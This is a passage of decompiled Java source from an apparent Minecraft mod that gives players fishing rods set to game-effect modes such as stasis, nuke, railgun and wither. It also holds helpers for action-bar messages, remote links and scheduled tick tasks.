      if (entityHit != null) {
         return entityHit.method_17784();
      } else {
         return blockHit.method_17783() == class_240.field_1333 ? null : endPos;
      }
   }

   private static int linkRod(class_2168 source, String mode, class_243 customPos) {
      class_3222 player = null;
      if (source.method_9228() instanceof class_3222 p) {
         player = p;
      } else if (source.method_9225()
         .method_18459(source.method_9222().field_1352, source.method_9222().field_1351, source.method_9222().field_1350, -1.0, false) instanceof class_3222 sp
         )
       {
         player = sp;
      }

      if (player == null) {
         sendActionBarError(source, "§cNo player found nearby to link.");
         return 0;
      }

      PlayerSettings settings = getSettings(player);
      class_1799 main = player.method_6047();
      class_1799 off = player.method_6079();
      boolean mainIsRod = main.method_7909() instanceof class_1787;
      boolean offIsRod = off.method_7909() instanceof class_1787;
      if (mainIsRod) {
         setRodMode(main, mode);
         class_2487 tag = ((class_9279)main.method_58695(class_9334.field_49628, class_9279.field_49302)).method_57461();
         tag.method_10582("OrbitalOwner", player.method_5667().toString());
         main.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
         if (mode.equals("stasis")) {
            class_243 coords = customPos != null ? customPos : player.method_73189();
            setStasisCoords(main, coords.field_1352 + "," + coords.field_1351 + "," + coords.field_1350);
            sendActionBarSuccess(player, "§aStasis Rod linked to: " + formatVec3(coords));
         } else {
            removeStasisCoords(main);
            String displayMode = mode.toUpperCase();
            sendActionBarSuccess(player, "§aRod linked to: " + displayMode);
         }

         return 1;
      } else if (offIsRod) {
         String mainArm = player.method_6068() == class_1306.field_6183 ? "Right" : "Left";
         sendActionBarError(player, "§cPlease hold the rod in your " + mainArm + " hand to link.");
         return 0;
      } else {
         sendActionBarError(player, "§cYou must be holding a fishing rod in your main hand.");
         return 0;
      }
   }

   private static int giveStasisRod(class_2168 source, Collection<class_3222> targets, class_243 pos, int amount, boolean isInfinite) {
      String coords = source.method_9225().method_27983().method_29177().toString() + "," + pos.field_1352 + "," + pos.field_1351 + "," + pos.field_1350;

      for (class_3222 player : targets) {
         for (int i = 0; i < amount; i++) {
            class_1799 rod = new class_1799(class_1802.field_8378);
            rod.method_57379(class_9334.field_49631, class_2561.method_43470("Stasis Rod"));
            setRodMode(rod, "stasis");
            setStasisCoords(rod, coords);
            if (isInfinite) {
               setInfinite(rod);
               rod.method_57379(class_9334.field_49630, class_3902.field_17274);
            } else {
               int dur = getSettings(player).stasisDurability;
               rod.method_57379(class_9334.field_49629, Math.max(0, 64 - dur));
            }

            player.method_31548().method_7394(rod);
         }
      }

      sendActionBarSuccess(source, "§aGiven " + amount + " Stasis Rods linked to " + formatVec3(pos));
      return 1;
   }

   private static int giveOrbitalRod(class_2168 source, Collection<class_3222> targets, String mode, String name, int amount, boolean isInfinite) {
      for (class_3222 player : targets) {
         for (int i = 0; i < amount; i++) {
            class_1799 rod = new class_1799(class_1802.field_8378);
            rod.method_57379(class_9334.field_49631, class_2561.method_43470(name));
            setRodMode(rod, mode);
            class_2487 tag = ((class_9279)rod.method_58695(class_9334.field_49628, class_9279.field_49302)).method_57461();
            tag.method_10582("OrbitalOwner", player.method_5667().toString());
            rod.method_57379(class_9334.field_49628, class_9279.method_57456(tag));
            if (mode.equalsIgnoreCase("mafia")) {
               class_2378<class_1887> enchantRegistry = source.method_9225().method_30349().method_30530(class_7924.field_41265);
               rod.method_7978((class_6880)enchantRegistry.method_46746(class_1893.field_9119).get(), 3);
               rod.method_7978((class_6880)enchantRegistry.method_46746(class_1893.field_9101).get(), 1);
            }

            if (isInfinite) {
               setInfinite(rod);
               rod.method_57379(class_9334.field_49630, class_3902.field_17274);
            } else if (!mode.equalsIgnoreCase("mafia")) {
               int dur = switch (mode.toLowerCase()) {
                  case "stab" -> getSettings(player).stabDurability;
                  case "nuke" -> getSettings(player).nukeDurability;
                  case "wolf" -> getSettings(player).wolfDurability;
                  case "railgun" -> getSettings(player).railgunDurability;
                  case "wither" -> getSettings(player).witherDurability;
                  case "boss" -> getSettings(player).bossDurability;
                  default -> 4;
               };
               rod.method_57379(class_9334.field_49629, Math.max(0, 64 - dur));
            }

            player.method_31548().method_7394(rod);
         }
      }

      sendActionBarSuccess(source, "§aGiven " + amount + " " + name);
      return 1;
   }

   public static void sendActionBarError(class_3222 player, String message) {
      if (player != null) {
         if (getSettings(player).chatWarnings) {
            player.method_7353(class_2561.method_43470(message), true);
         }
      }
   }

   public static void sendActionBarSuccess(class_3222 player, String message) {
      if (player != null) {
         if (getSettings(player).chatFeedback) {
            player.method_7353(class_2561.method_43470(message), true);
         }
      }
   }

   private static void sendActionBarError(class_2168 source, String message) {
      if (source.method_9228() instanceof class_3222 player) {
         sendActionBarError(player, message);
      } else {
         source.method_9213(class_2561.method_43470(message));
      }
   }

   private static void sendActionBarSuccess(class_2168 source, String message) {
      if (source.method_9228() instanceof class_3222 player) {
         sendActionBarSuccess(player, message);
      } else {
         source.method_9226(() -> class_2561.method_43470(message), false);
      }
   }

   public static void setRemoteLink(UUID player, String mode, String pos) {
      PlayerSettingsManager.remoteLinks.put(player, new OrbitalStrike.RemoteLink(mode, pos));
      PlayerSettingsManager.save();
   }

   public static OrbitalStrike.RemoteLink getRemoteLink(UUID player) {
      return (OrbitalStrike.RemoteLink)PlayerSettingsManager.remoteLinks.get(player);
   }

   public static void clearRemoteLink(UUID player) {
      PlayerSettingsManager.remoteLinks.remove(player);
      PlayerSettingsManager.save();
   }

   public static class Easing {
      public static double outQuad(double start, double end, double t) {
         return start + (end - start) * (1.0 - (1.0 - t) * (1.0 - t));
      }
   }

   @FunctionalInterface
   private interface NestedCommandExecutor {
      int execute(CommandContext<class_2168> var1, int var2) throws CommandSyntaxException;
   }

   public record RemoteLink(String mode, String pos) {
   }

   private static class StabChain {
      final UUID chainId = UUID.randomUUID();
      final class_3218 level;
      final Queue<class_243> targets;
      final int depth;
      final PlayerSettings settings;
      UUID trackingEntity = null;

      public StabChain(class_3218 level, Queue<class_243> targets, int depth, PlayerSettings settings) {
         this.level = level;
         this.targets = targets;
         this.depth = depth;
         this.settings = settings;
      }
   }

   private static class ThornsSession {
      final class_3218 level;
      final List<UUID> victims;
      int delayRemaining;
      final int interval;
      int tickTimer = 0;

      public ThornsSession(class_3218 level, List<UUID> victims, int delay, int interval) {
         this.level = level;
         this.victims = victims;
         this.delayRemaining = delay;
         this.interval = interval;
      }
   }

   private static class TickTask {
      int delayRemaining;
      final Runnable action;

      public TickTask(int delay, Runnable action) {
         this.delayRemaining = delay;
         this.action = action;
      }
   }
}
